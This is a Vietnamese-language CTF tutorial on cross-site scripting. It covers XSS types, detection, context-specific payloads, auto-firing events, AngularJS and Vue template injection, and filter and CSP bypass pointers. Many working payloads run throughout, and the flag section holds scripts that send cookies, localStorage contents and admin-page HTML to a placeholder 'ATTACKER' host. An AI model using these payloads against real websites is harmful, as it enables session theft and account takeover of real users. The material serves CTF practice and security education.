# Cross-Site Scripting (XSS)

XSS xảy ra khi trang web đưa dữ liệu của bạn vào HTML hoặc JavaScript mà không xử lý đúng cách, khiến **trình duyệt của người xem chạy mã JavaScript do bạn viết**. Mã đó chạy với quyền của người xem: đọc được cookie (nếu không có `HttpOnly`), đọc được các trang họ đang đăng nhập, gửi request thay họ.

Trong CTF, "người xem" gần như luôn là **một con bot đóng vai admin**. Bạn gửi một đường link hoặc một bình luận, bot mở nó bằng Chrome chạy ngầm, và flag nằm trong cookie của bot hoặc trong trang chỉ admin mới xem được. Việc của bạn: làm JavaScript chạy trên trình duyệt của bot, rồi gửi flag về máy mình.

![Luồng tấn công XSS với bot admin](hinh-anh/luong-tan-cong-bot.svg)

> **Môi trường đã chạy thử:** Chromium 156, với một máy chủ thử viết riêng gồm 156 ca kiểm thử (payload, bộ lọc giả lập, CSP, máy nhận dữ liệu ở origin khác). AngularJS 1.8.3, Vue 3.5 và Vue 2.7. Mục [Lấy flag](#lấy-flag) chạy thêm trên một lab giấu flag thật ở cookie, `localStorage` và trang admin. Các dòng ghi "chưa thử" là kỹ thuật lấy từ tài liệu, chưa chạy lại được. Firefox và Safari có thể khác ở một vài payload hiếm.

## Mục lục

- [Hiểu nhanh lỗ hổng](#hiểu-nhanh-lỗ-hổng)
- [Dấu hiệu nhận biết](#dấu-hiệu-nhận-biết)
- [Phát hiện nhanh](#phát-hiện-nhanh)
- [Chọn payload theo chỗ dữ liệu xuất hiện](#chọn-payload-theo-chỗ-dữ-liệu-xuất-hiện)
- [Payload tự chạy, không cần ai bấm](#payload-tự-chạy-không-cần-ai-bấm)
- [DOM XSS: lỗi nằm trong JavaScript của trang](#dom-xss-lỗi-nằm-trong-javascript-của-trang)
- [Template phía trình duyệt: AngularJS, Vue](#template-phía-trình-duyệt-angularjs-vue)
- [Vượt bộ lọc và CSP](#vượt-bộ-lọc-và-csp)
- [Khi không thấy kết quả](#khi-không-thấy-kết-quả)
- [Lấy flag](#lấy-flag)
- [Công cụ](#công-cụ)
- [Trang chi tiết](#trang-chi-tiết)
- [Luyện tập](#luyện-tập)
- [Tham khảo](#tham-khảo)

## Hiểu nhanh lỗ hổng

Một trang tìm kiếm viết bằng PHP:

```php
echo "<p>Kết quả cho: " . $_GET["q"] . "</p>";
```

Gửi `?q=<img src=x onerror=alert(1)>` thì trang trả về `<p>Kết quả cho: <img src=x onerror=alert(1)></p>`. Trình duyệt thấy một thẻ ảnh thật, tải ảnh `x` thất bại, và chạy đoạn mã trong `onerror`.

XSS chia làm ba loại theo **chỗ payload nằm**:

| Loại | Payload nằm ở đâu | Chỗ hay gặp |
|---|---|---|
| Reflected | Trong request. Server in lại ngay trong phản hồi | Ô tìm kiếm, trang lỗi, tham số `?msg=` |
| Stored | Được lưu lại, ai mở trang cũng dính | Bình luận, tên hiển thị, ticket hỗ trợ, ghi chú gửi admin |
| DOM-based | JavaScript của trang tự lấy dữ liệu (URL, `postMessage`...) rồi ghi vào trang. Server có thể không hề thấy payload | `location.hash` đưa vào `innerHTML` |

`alert(1)` chỉ là cách chứng minh mã đã chạy. Khi làm bài, payload cuối cùng phải **gửi dữ liệu về máy bạn**, vì bot không có màn hình để bạn nhìn hộp thoại. Lưu ý thêm: Chrome chặn `alert()` trong iframe khác origin, nên khi payload nằm trong iframe như vậy, hãy thử bằng `print()`.

## Dấu hiệu nhận biết

**Tính năng hay dính:**

- Có nút **"Báo cáo cho admin"**, "Gửi link cho quản trị viên xem", "Admin sẽ duyệt bài của bạn". Gặp tính năng này thì gần như chắc chắn đề muốn bạn làm XSS (hoặc CSRF).
- Ô tìm kiếm, trang lỗi, trang 404 in lại dữ liệu bạn gửi.
- Bình luận, hồ sơ, tên người dùng, tiêu đề ticket, xem trước Markdown hoặc HTML.
- Tải lên tệp SVG, HTML, hoặc tệp bất kỳ rồi xem lại được trên cùng tên miền, xem [File Upload](../File-Upload/README.md).

**Dấu hiệu trong mã nguồn trang:**

- JavaScript đọc `location.search`, `location.hash`, `document.referrer`, `window.name`, `event.data` của `postMessage`, rồi đưa vào `innerHTML`, `document.write`, `eval`, `location`, `$()`.
- Có `ng-app` (AngularJS) hoặc Vue dùng template ngay trong HTML.

**Dấu hiệu trong header:** không có `Content-Security-Policy`, cookie phiên thiếu `HttpOnly`. Cả hai cho biết đường lấy flag sẽ dễ hơn.

## Phát hiện nhanh

**Bước 1: gửi một chuỗi đánh dấu** có chữ dễ tìm và các ký tự đặc biệt, ví dụ `p2h'"<>`. Tìm chuỗi `p2h` trong phản hồi (Burp, hoặc Ctrl+U trên trình duyệt) và trả lời hai câu hỏi:

1. Chuỗi xuất hiện **ở đâu**: giữa các thẻ, trong thuộc tính, trong thẻ `<script>`?
2. Ký tự nào **còn nguyên**, ký tự nào bị đổi thành `&lt;`, `&quot;`, `\'`, hoặc bị xoá?

**Bước 2: với DOM XSS**, Ctrl+U không giúp được gì vì payload được JavaScript chèn vào sau khi trang tải. Hãy mở DevTools, tab Elements, rồi tìm chuỗi đánh dấu ở đó.

**Bước 3: thử biểu thức template** `{{7*7}}`. Nếu trên trang hiện `49` (mà mã nguồn gốc vẫn là `{{7*7}}`), trang đang dùng template phía trình duyệt. Nếu chính server trả về `49`, đó là [SSTI](../Server-Side-Template-Injection/README.md), một lỗi nặng hơn nhiều.

## Chọn payload theo chỗ dữ liệu xuất hiện

![Ngữ cảnh XSS](hinh-anh/ngu-canh.svg)

| Dữ liệu xuất hiện | Thử đầu tiên | Chi tiết |
|---|---|---|
| Giữa các thẻ: `<p>DỮ_LIỆU</p>` | `<img src=x onerror=alert(1)>` | [Giữa các thẻ HTML](Theo-Ngu-Canh.md#giữa-các-thẻ-html) |
| Thuộc tính có nháy: `value="DỮ_LIỆU"` | `"><img src=x onerror=alert(1)>` | [Thuộc tính có dấu nháy](Theo-Ngu-Canh.md#thuộc-tính-có-dấu-nháy) |
| Thuộc tính, nhưng `<>` bị mã hoá | `" autofocus onfocus=alert(1) x="` | [Thuộc tính có dấu nháy](Theo-Ngu-Canh.md#thuộc-tính-có-dấu-nháy) |
| Trong `href`, `src`, `action` | `javascript:alert(1)` | [Thuộc tính chứa URL](Theo-Ngu-Canh.md#thuộc-tính-chứa-url) |
| Trong chuỗi JavaScript: `var s='DỮ_LIỆU'` | `'-alert(1)-'` hoặc `</script><img src=x onerror=alert(1)>` | [Chuỗi trong thẻ script](Theo-Ngu-Canh.md#chuỗi-trong-thẻ-script) |
| Trong template literal: `` `DỮ_LIỆU` `` | `${alert(1)}` | [Template literal](Theo-Ngu-Canh.md#template-literal) |
| Trong `<textarea>`, `<title>`, `<style>`, chú thích | Đóng thẻ trước: `</textarea><img src=x onerror=alert(1)>` | [Thẻ đặc biệt](Theo-Ngu-Canh.md#các-thẻ-đặc-biệt-textarea-title-style-chú-thích) |
| `{{7*7}}` thành `49` trên trình duyệt | `{{constructor.constructor('alert(1)')()}}` | [Template phía trình duyệt](#template-phía-trình-duyệt-angularjs-vue) |

## Payload tự chạy, không cần ai bấm

Bot không di chuột, không bấm gì cả. Vì vậy chỉ những sự kiện **tự kích hoạt** mới có ích. Mọi dòng dưới đây đều đã chạy thử:

| Payload | Ghi chú |
|---|---|
| `<script>alert(1)</script>` | Chạy khi trang được tải. **Không** chạy khi được chèn bằng `innerHTML` |
| `<img src=x onerror=alert(1)>` | Ảnh lỗi thì gọi `onerror`. Chạy cả khi chèn bằng `innerHTML` |
| `<svg onload=alert(1)>` | Ngắn, chạy cả khi chèn bằng `innerHTML` |
| `<body onload=alert(1)>`, `<body onpageshow=alert(1)>` | Trình duyệt gắn thêm sự kiện vào thẻ `body` có sẵn |
| `<details open ontoggle=alert(1)>` | Hay lọt các bộ lọc chỉ chặn `onerror`, `onload` |
| `<iframe onload=alert(1)>`, `<style onload=alert(1)></style>` | |
| `<svg><animate onbegin=alert(1) attributeName=x dur=1s>` | Cũng chạy với `<set>`, `<animatetransform>` |
| `<style>@keyframes x{}</style><xss style="animation-name:x" onanimationstart=alert(1)></xss>` | Cần được chèn thẻ `<style>`, hoặc trang có sẵn một `@keyframes` |
| `<video><source onerror=alert(1)></video>`, `<audio src=x onerror=alert(1)>` | |
| `<xss oncontentvisibilityautostatechange=alert(1) style=display:block;content-visibility:auto>` | Sự kiện mới của Chrome, không cần thẻ quen thuộc nào |
| `<input autofocus onfocus=alert(1)>` | Cần cửa sổ trình duyệt đang được focus (xem lưu ý bên dưới) |
| `<xss id=x tabindex=1 onfocus=alert(1)>` kèm URL kết thúc bằng `#x` | Trình duyệt focus phần tử có id trùng fragment |

Lưu ý về `onfocus`: trong lúc kiểm thử, `autofocus` luôn đặt focus đúng phần tử, nhưng sự kiện `focus` **chỉ chạy khi cửa sổ trình duyệt đang được focus**. Bot chạy ngầm thường thoả điều kiện này. Còn khi bạn tự thử trên một tab nằm sau cửa sổ khác, có thể bạn sẽ không thấy gì cho tới khi bấm vào trang. Đừng vội kết luận payload hỏng.

Hai payload **không chạy** trên Chromium 156 dù hay thấy trên mạng: `<marquee onstart=alert(1)>` và `<object data="javascript:alert(1)">`.

## DOM XSS: lỗi nằm trong JavaScript của trang

Với DOM XSS, bạn đọc JavaScript của trang để tìm đường đi từ **nguồn** (nơi bạn kiểm soát dữ liệu) tới **đích** (nơi dữ liệu biến thành HTML hoặc mã).

| Nguồn | Bạn kiểm soát bằng cách |
|---|---|
| `location.search`, `location.hash`, `location.href` | Gửi link cho bot |
| `document.referrer` | Bot đi từ trang của bạn sang |
| `window.name` | Trang của bạn đặt tên cửa sổ rồi chuyển hướng |
| `event.data` trong `addEventListener('message', ...)` | Trang của bạn gọi `postMessage` tới trang mục tiêu (mở trong iframe hoặc cửa sổ mới) |
| `localStorage`, cookie | Một lỗi khác cho phép bạn ghi vào đó |

Mỗi đích chạy được loại payload khác nhau (đã chạy thử):

| Đích | `<script>` | `<img src=x onerror=...>` | `javascript:` |
|---|---|---|---|
| `innerHTML` | Không chạy | Chạy | |
| `document.write` | Chạy | Chạy | |
| `location = ...`, `location.href = ...` | | | Chạy |
| `eval(...)`, `setTimeout("...")`, `Function(...)` | Dữ liệu của bạn chính là mã JavaScript, không cần thẻ nào | | |

`outerHTML` và `insertAdjacentHTML` tuân theo cùng quy tắc với `innerHTML`. jQuery thì khác (chưa thử): `.html()`, `.append()` chạy cả thẻ `<script>`, còn `$(chuỗi)` ở các bản jQuery cũ sẽ tạo HTML nếu chuỗi trông giống thẻ.

Mẹo: dữ liệu trong `location.hash` (sau dấu `#`) **không được gửi lên server**. Nếu trang lấy dữ liệu từ đó, mọi bộ lọc hay WAF phía server đều không thấy payload của bạn.

Để tìm nhanh, mở DevTools, tab Sources, tìm (Ctrl+Shift+F) các từ `innerHTML`, `document.write`, `eval(`, `location.hash`, `postMessage`. Burp Suite còn có **DOM Invader** trong trình duyệt tích hợp, tự đánh dấu đường đi từ nguồn tới đích.

## Template phía trình duyệt: AngularJS, Vue

Khi trang dùng AngularJS (`ng-app`) hoặc Vue với template viết ngay trong HTML, mọi `{{ ... }}` nằm trong vùng đó được **trình duyệt tính toán**. Payload chỉ cần dấu ngoặc nhọn, nên chạy được cả khi server đã mã hoá `<`, `>`, `"`.

Trong biểu thức template bạn không gọi thẳng `alert` được, vì biểu thức chỉ nhìn thấy dữ liệu của template. Mẹo chung: lấy một hàm bất kỳ, đi tới `.constructor` (chính là `Function`), tạo hàm mới từ chuỗi mã rồi gọi nó. Hàm mới chạy ở phạm vi toàn cục nên thấy được `alert`, `document`, `fetch`.

| Framework | Payload | Kết quả thử |
|---|---|---|
| AngularJS 1.6 trở lên | `{{constructor.constructor('alert(1)')()}}` | Chạy (1.8.3) |
| AngularJS 1.6 trở lên | `{{$on.constructor('alert(1)')()}}` | Chạy (1.8.3) |
| Vue 3 | `{{_toDisplayString.constructor('alert(1)')()}}` | Chạy trong mọi trường hợp đã thử |
| Vue 3 | `{{_openBlock.constructor('alert(1)')()}}` | Chỉ chạy khi template có thẻ HTML khác. Template chỉ có chữ thì lỗi |
| Vue 3 | `{{_Vue.h.constructor('alert(1)')()}}` | Chạy |
| Vue 3 | `{{constructor.constructor('alert(1)')()}}` | **Không** chạy |
| Vue 2 | `{{constructor.constructor('alert(1)')()}}` | Chạy (2.7) |
| Vue 2 | `{{_c.constructor('alert(1)')()}}` | Chạy (2.7) |

AngularJS **trước 1.6** có "sandbox" chặn các cách trên. Mỗi bản có payload vượt sandbox riêng, hãy kiểm tra phiên bản (`angular.version.full` trong Console) rồi tra theo bản đó. Khi CSP chặn `eval`, xem [AngularJS khi CSP chặn eval](CSP.md#angularjs-khi-csp-chặn-eval).

## Vượt bộ lọc và CSP

- Bị chặn thẻ, sự kiện, dấu cách, dấu ngoặc tròn, từ khoá `alert`, `javascript:`: xem [Vượt bộ lọc XSS](Vuot-Bo-Loc.md).
- Payload đã nằm trong trang nhưng không chạy, Console báo lỗi `Content Security Policy`: xem [Vượt CSP](CSP.md).
- Cách dò bộ lọc nói chung: [Đọc bộ lọc](../00-Phuong-Phap/03-Vuot-Bo-Loc.md).

## Khi không thấy kết quả

- **Bot không có màn hình**, nên dùng payload gửi dữ liệu ra ngoài ngay từ đầu, đừng dựa vào `alert`. Tệ hơn, nếu bot không xử lý hộp thoại thì `alert` có thể chặn luôn phần mã đứng sau nó.
- **Kiểm tra bot có ghé trang không** bằng một payload không cần JavaScript: `<img src="https://ATTACKER/ping">`. Có request tới máy bạn nghĩa là bot đã mở trang. Không có thì có thể bot chưa chạy, hoặc CSP chặn ảnh từ ngoài.
- **Stored XSS chỉ hiện trong trang quản trị** (blind XSS): dùng `<script src="https://ATTACKER/x.js"></script>`. Bạn sửa `x.js` trên máy mình bất cứ lúc nào mà không phải gửi lại payload.
- **Payload chạy nhưng không có dữ liệu gửi về:** CSP có thể chặn `fetch` và ảnh tới tên miền lạ. Chuyển sang `location = 'https://ATTACKER/?d=' + ...`, xem [Khi CSP chặn gửi dữ liệu ra ngoài](Lay-Du-Lieu.md#khi-csp-chặn-gửi-dữ-liệu-ra-ngoài).
- **Ô nhập bị giới hạn độ dài:** đưa mã vào phần `#` của URL, xem [Giới hạn độ dài](Vuot-Bo-Loc.md#giới-hạn-độ-dài).

## Lấy flag

`alert(1)` bật lên chỉ chứng minh JavaScript chạy được. Flag nằm trên trình duyệt của bot, và việc của bạn là chọn đúng payload cho đúng chỗ cất. Bảng dưới đã chạy thử trên Chromium, với một trình duyệt đóng vai bot có đủ năm chỗ cất flag: cookie thường, cookie phiên `HttpOnly` mở được trang `/admin`, cookie chỉ gửi cho đường dẫn `/admin`, `localStorage`, và một trang có CSP. Máy nhận dữ liệu nằm ở origin khác, giống thực tế.

| Flag nằm ở | Payload | Kết quả thử |
|---|---|---|
| Cookie thường | `<script>fetch('https://ATTACKER/?d='+encodeURIComponent(document.cookie))</script>` | Nhận được `flag=FLAG{...}`. Cookie `HttpOnly` không có mặt |
| Cookie thường, không dùng được thẻ `<script>` | `<img src=x onerror="new Image().src='https://ATTACKER/?d='+btoa(document.cookie)">` | Nhận được cookie dạng base64 |
| Trang chỉ admin xem được (cookie phiên `HttpOnly`) | `<script>fetch('/admin').then(r=>r.text()).then(t=>fetch('https://ATTACKER/',{method:'POST',body:t}))</script>` | Nhận được nguyên HTML trang admin, có flag |
| Cookie gắn `Path=/admin` | `<script>var f=document.createElement('iframe');f.src='/admin';f.onload=()=>fetch('https://ATTACKER/?d='+encodeURIComponent(f.contentDocument.cookie));document.body.appendChild(f)</script>` | Nhận được cả cookie của `/admin`, giải thích ở [Cookie chỉ gửi cho một đường dẫn](Lay-Du-Lieu.md#cookie-chỉ-gửi-cho-một-đường-dẫn) |
| `localStorage` | `<script>fetch('https://ATTACKER/?d='+encodeURIComponent(JSON.stringify(localStorage)))</script>` | Nhận được `{"token":"FLAG{...}"}` |
| Trang có CSP `default-src 'self'` | `<script>location='https://ATTACKER/?d='+encodeURIComponent(document.cookie)</script>` | `fetch` ra ngoài bị CSP chặn, còn chuyển trang thì vẫn đi |
| Bot không ra được Internet | `<script>fetch('/admin').then(r=>r.text()).then(t=>fetch('/api/binh-luan',{method:'POST',body:t}))</script>` | Nội dung trang admin hiện ra ở trang bình luận, giải thích ở [Bot không ra được Internet](Lay-Du-Lieu.md#bot-không-ra-được-internet) |
| Flag chỉ hiện khi tài khoản của bạn được nâng quyền | Bắt bot gửi request nâng quyền thay bạn, kèm token CSRF đọc từ trang | Xem [Gửi request thay admin](Lay-Du-Lieu.md#gửi-request-thay-admin) |

Ba điều rút ra khi thử:

- **Đặt payload vào URL thì mã hoá nó trước**, vì `+`, `&`, `#`, dấu cách đều làm hỏng tham số. Cách nhanh: gõ `encodeURIComponent("<script>...</script>")` vào Console.
- **Không biết flag ở cookie hay ở trang**, hãy gửi tất cả trong một lần bằng [payload blind XSS trọn gói](Lay-Du-Lieu.md#payload-blind-xss-trọn-gói).
- **Máy nhận nên chạy `https://`** khi trang bị XSS chạy `https`. Trình duyệt chặn hoặc tự đổi sang `https` các request `http` đi ra từ một trang `https` (mixed content), và dữ liệu không tới được máy bạn.

Payload mẫu cho mọi trường hợp, máy nhận dữ liệu và mẹo làm việc với bot nằm trong [Lấy dữ liệu và hành động thay nạn nhân](Lay-Du-Lieu.md).

## Công cụ

- **Burp Suite:** Repeater để thử nhanh, Intruder (danh sách nhỏ, có giới hạn tốc độ) để dò thẻ và sự kiện nào bị chặn, DOM Invader cho DOM XSS và `postMessage`, Collaborator để nhận dữ liệu.
- **DevTools:** tab Elements xem trang sau khi JavaScript chạy, Console xem lỗi CSP, Sources để tìm đích nguy hiểm và đặt breakpoint.
- **Máy nhận dữ liệu:** webhook.site, Burp Collaborator, interactsh, hoặc một máy chủ nhỏ của bạn (có mẫu trong [Lấy dữ liệu](Lay-Du-Lieu.md#chuẩn-bị-máy-nhận)).
- [XSS cheat sheet của PortSwigger](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet): tra sự kiện nào chạy trên trình duyệt nào, chép danh sách thẻ và sự kiện để dò bằng Intruder.
- [CSP Evaluator](https://csp-evaluator.withgoogle.com/): dán CSP vào để thấy ngay chỗ yếu.
- CyberChef để giải base64 và URL dữ liệu nhận được.

## Trang chi tiết

| Trang | Nội dung |
|---|---|
| [XSS theo ngữ cảnh](Theo-Ngu-Canh.md) | Payload cho từng chỗ dữ liệu xuất hiện: giữa thẻ, thuộc tính, URL, `srcdoc`, thuộc tính sự kiện, trong `<script>`, các thẻ đặc biệt |
| [Vượt bộ lọc XSS](Vuot-Bo-Loc.md) | Bị chặn thẻ, sự kiện, dấu cách, ngoặc tròn, từ khoá, `javascript:`. Chỗ nào được giải mã. Giới hạn độ dài |
| [Vượt CSP](CSP.md) | Đọc CSP và các cách vượt: tệp tải lên, JSONP, `<base>`, nonce, AngularJS, dangling markup |
| [Lấy dữ liệu và hành động thay nạn nhân](Lay-Du-Lieu.md) | Lấy cookie, đọc trang admin, gửi request kèm token CSRF, lấy dữ liệu khi CSP chặn |

## Luyện tập

- [PortSwigger Web Security Academy: Cross-site scripting](https://portswigger.net/web-security/cross-site-scripting), kèm các chủ đề DOM-based vulnerabilities và Content Security Policy. Payload của từng lab nằm trong thư mục `PayLoadsLabPortSwigger` của repo.
- [XSS Game của Google](https://xss-game.appspot.com/): 6 màn ngắn, hợp để làm quen.
- Root-Me: nhóm thử thách XSS trong mục Web Client.

## Tham khảo

- [PayloadsAllTheThings: XSS Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection)
- [PortSwigger: Cross-site scripting](https://portswigger.net/web-security/cross-site-scripting) và [XSS cheat sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet)
- [HackTricks: XSS](https://hacktricks.wiki/en/pentesting-web/xss-cross-site-scripting/index.html)
